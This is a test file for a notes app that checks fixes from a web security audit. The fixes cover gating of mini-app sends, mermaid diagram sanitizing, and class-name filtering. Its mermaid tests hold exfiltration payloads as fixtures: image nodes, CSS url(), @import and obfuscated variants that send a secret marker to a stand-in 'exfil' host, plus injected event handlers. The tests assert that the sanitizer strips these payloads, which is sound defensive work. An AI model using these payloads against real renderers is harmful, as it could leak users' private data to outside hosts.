/// <reference types="node" />
import { beforeAll, describe, expect, it } from 'vitest';
import fs from 'node:fs';
import path from 'node:path';
import { setLanguage } from '@vault/shared';
import { renderMarkdown, safeClassNames } from '@vault/markdown';
import { MERMAID_PURIFY, safeMermaidSource, sanitizeMermaidSvg, safeMermaidCss } from '../../../packages/editor/src/mermaid-sanitize';
import { appSendMode, APP_SEND_GAP_MS } from '../src/screens/ai/ui/app-send';

/** Fixes from the web audit of 2.24 (docs/plans/2026-11-06-pruefung/runde1-web.md): W1-01, W1-02, W1-03, W1-08, W1-09, W1-10. */

const ROOT = path.resolve(new URL('.', import.meta.url).pathname, '../../..');
const read = (file: string) => fs.readFileSync(path.join(ROOT, file), 'utf8');

beforeAll(() => setLanguage('de'));

describe('W1-01: a mini app sends only with the user in its frame', () => {
  it('direct only with focus in the frame, an activation and once per window; else the chip', () => {
    expect(appSendMode({ focused: true, active: true, sinceLastDirect: Infinity })).toBe('direct');
    // Posted on its own while the chat opens (the click on the chat gave the page an activation, the frame no focus).
    expect(appSendMode({ focused: false, active: true, sinceLastDirect: Infinity })).toBe('confirm');
    expect(appSendMode({ focused: true, active: false, sinceLastDirect: Infinity })).toBe('confirm');
    // A burst after one click: the second one waits for "Senden".
    expect(appSendMode({ focused: true, active: true, sinceLastDirect: APP_SEND_GAP_MS - 1 })).toBe('confirm');
  });

  it('the host decides (not the shim) and shows "Senden"/"Verwerfen"', () => {
    const view = read('apps/web/src/screens/ai/ui/AppView.tsx');
    expect(view).not.toMatch(/m\.type === 'vault-app-send'\) cb\.current\.onSend/);
    expect(view).toMatch(/appSendMode\(\{[\s\S]*document\.activeElement === frame\.current[\s\S]*navigator\.userActivation\?\.isActive/);
    expect(view).toContain("t('Die Mini-App möchte senden:')");
    expect(view).toContain("{t('Verwerfen')}");
  });
});

describe('W1-02: mermaid loads nothing from elsewhere', () => {
  it('directives cannot set CSS, theme values, fonts or the sanitizer', () => {
    const src = read('packages/editor/src/mermaid.ts');
    const secure = src.match(/secure: \[([^\]]*)\]/)?.[1] ?? '';
    for (const key of ['themeCSS', 'themeVariables', 'fontFamily', 'altFontFamily', 'dompurifyConfig', 'securityLevel', 'secure']) expect(secure).toContain(`'${key}'`);
    expect(src).toContain('return { svg: sanitizeMermaidSvg(svg) };');
  });

  it('vector a: an image node or <img> label is dropped', () => {
    const svg = '<svg><g class="node"><image href="https://audit8-exfil.invalid/ai-mermaid-img.png?d=GEHEIM" width="10"></image><foreignObject><div><img src="https://audit8-exfil.invalid/x.png?d=GEHEIM"><span>Text</span></div></foreignObject></g></svg>';
    const out = sanitizeMermaidSvg(svg);
    expect(out).not.toContain('audit8-exfil');
    expect(out).toContain('<span>Text</span>');
  });

  it('vector b: url() in themeCSS, style lines and presentation attributes is disarmed; url(#id) stays', () => {
    const svg = [
      '<svg id="m"><style>#m .node rect{fill:url(https://audit8-exfil.invalid/ai-mermaid-fill?d=GEHEIM)} #m .x{fill:url(#grad)}</style>',
      '<rect style="fill:url(&quot;https://audit8-exfil.invalid/a&quot;)" fill="url(https://audit8-exfil.invalid/b)" marker-end="url(#arrow)"/>',
      '<style>@import "https://audit8-exfil.invalid/c.css"; .y{background:image-set("https://audit8-exfil.invalid/d.png" 1x)} .z{background:u\\72l(https://audit8-exfil.invalid/e)} .w{background:u/**/rl(x)}</style>',
      '<svg:style>.q{fill:&#117;rl(https://audit8-exfil.invalid/f)}</svg:style>',
      '<use href="https://audit8-exfil.invalid/g.svg#x"/><a href="https://example.org/ok"><text>Link</text></a><path xlink:href="https://audit8-exfil.invalid/h"/>',
      '</svg>',
    ].join('');
    const out = sanitizeMermaidSvg(svg);
    // Whatever is left of the bad addresses is no longer inside a url()/image-set()/@import that loads.
    expect(out).not.toMatch(/(?<!x-)url\(\s*(?:"|&quot;|')?\s*https?:/i);
    expect(out).not.toMatch(/(?<!x-)image-set\(/i);
    expect(out).not.toMatch(/@import/i);
    expect(out).not.toContain('<use');
    expect(out).not.toContain('audit8-exfil.invalid/h');
    expect(out).toContain('url(#grad)');
    expect(out).toContain('marker-end="url(#arrow)"');
    expect(out).toContain('<a href="https://example.org/ok">');
    expect(safeMermaidCss('fill:#fff;stroke:#000')).toBe('fill:#fff;stroke:#000');
  });

  it('the source: image nodes lose their address, CSS lines and front matter are disarmed, labels stay', () => {
    const src = [
      '---',
      'config:',
      '  themeCSS: ".a{fill:url(https://audit8-exfil.invalid/fm)}"',
      '---',
      'flowchart TD',
      '  A["url(x) im Text"] --> C',
      '  C@{ img: "https://audit8-exfil.invalid/img.png?d=GEHEIM", label: "Bild", pos: "t", h: 60 }',
      '  D@{ label: "Zwei", img: \'https://audit8-exfil.invalid/2.png\' }',
      '  classDef boese fill:#f96,background:url(//audit8-exfil.invalid/c)',
      '  style A fill:u\\72l(https://audit8-exfil.invalid/s)',
      '%%{init: {"themeCSS": ".n{fill:url(https://audit8-exfil.invalid/i)}"}}%%',
    ].join('\n');
    const out = safeMermaidSource(src);
    expect(out).not.toMatch(/img\s*:/);
    expect(out).toContain('C@{ label: "Bild", pos: "t", h: 60 }');
    expect(out).toContain('D@{ label: "Zwei" }');
    expect(out).toContain('A["url(x) im Text"]');
    expect(out.match(/x-url\(/g)).toHaveLength(4);
    expect(out).not.toContain('u\\72l');
    // Labels may not bring pictures, media or inline styles into the page while mermaid measures them.
    expect(MERMAID_PURIFY.FORBID_TAGS).toEqual(expect.arrayContaining(['img', 'image', 'style', 'video', 'iframe']));
    expect(MERMAID_PURIFY.FORBID_ATTR).toContain('style');
    expect(read('packages/editor/src/mermaid.ts')).toContain('mermaid.render(id, safeMermaidSource(source))');
  });

  it('event handlers and src attributes go', () => {
    const out = sanitizeMermaidSvg('<svg><g onclick="alert(1)" data-x="1"><rect onload="x()" src="https://evil/x" width="3"/></g></svg>');
    expect(out).toBe('<svg><g data-x="1"><rect width="3"/></g></svg>');
  });
});

describe('W1-03: classes from content', () => {
  it('only the renderer\'s own classes and user-… stay', () => {
    expect(safeClassNames(['modal-backdrop', 'modal', 'callout', 'internal-link', 'user-karte', 'hl-red', 'language-js', 'embed-note', 'toast'])).toEqual(['callout', 'internal-link', 'user-karte', 'hl-red', 'language-js', 'embed-note']);
  });

  it('a note cannot lay an app layer over the app; Obsidian features keep their classes', () => {
    const html = renderMarkdown('<div class="modal-backdrop">x</div>\n\n<div class="user-box sidebar">y</div>\n\n> [!info] Titel\n> Inhalt\n\n- [ ] offen\n\n[[Andere]] #tag ==mark==\n\n```js\nlet a = 1;\n```\n\nText[^1]\n\n[^1]: Fuß\n', { resolve: () => 'Andere.md' } as any);
    expect(html).not.toContain('modal-backdrop');
    expect(html).not.toMatch(/class="[^"]*\bsidebar\b/);
    expect(html).toContain('class="user-box"');
    expect(html).toMatch(/class="callout"/);
    expect(html).toContain('callout-title');
    expect(html).toContain('task-list-item');
    expect(html).toContain('internal-link');
    expect(html).toMatch(/class="tag"/);
    expect(html).toContain('language-js');
    expect(html).toContain('footnotes');
  });

  it('rendered content is its own stacking context', () => {
    expect(read('apps/web/src/styles.css')).toContain('.markdown-body { isolation: isolate; }');
  });
});

describe('W1-08, W1-09, W1-10', () => {
  it('no source maps unless asked for; the build pre-compresses', () => {
    const vite = read('apps/web/vite.config.ts');
    expect(vite).toContain('sourcemap: process.env.VAULT_SOURCEMAP ? true : false');
    expect(vite).toMatch(/brotliCompressSync[\s\S]*gzipSync/);
  });

  it('web links in text and note widgets open in a new tab, the text is rendered once per change', () => {
    const w = read('apps/web/src/screens/overview/Widgets.tsx');
    expect(w).toMatch(/function widgetLinkClick[\s\S]*openExternal\(href\)/);
    expect(w).toContain('onClick={(e) => widgetLinkClick(e)}');
    expect(w).toContain('onClick={(e) => widgetLinkClick(e, open)}');
    expect(w).toContain('const html = useMemo(() => renderMarkdown(filled), [filled]);');
  });

  it('zod runs without its eval probe, set before any schema exists', () => {
    const main = read('apps/web/src/main.tsx');
    expect(main.indexOf("import './lib/zod-config';")).toBeGreaterThanOrEqual(0);
    expect(main.indexOf("import './lib/zod-config';")).toBeLessThan(main.indexOf('import {'));
    expect(read('apps/web/src/lib/zod-config.ts')).toContain('config({ jitless: true });');
  });
});
